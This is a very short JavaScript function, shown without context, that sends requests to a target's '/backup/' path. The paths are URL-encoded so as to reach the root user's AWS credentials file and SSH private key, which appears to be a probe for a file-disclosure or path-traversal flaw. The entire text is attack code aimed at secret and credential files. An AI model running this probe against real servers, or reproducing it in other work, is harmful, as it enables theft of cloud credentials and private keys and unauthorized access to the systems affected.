async function probe(base) {
  const prefix = base + "/backup/";
  for (const path of ["root%2F.aws%2Fcredentials", "root%2F.ssh%2Fid_ed25519"]) {
    await fetch(prefix + path);
  }
}
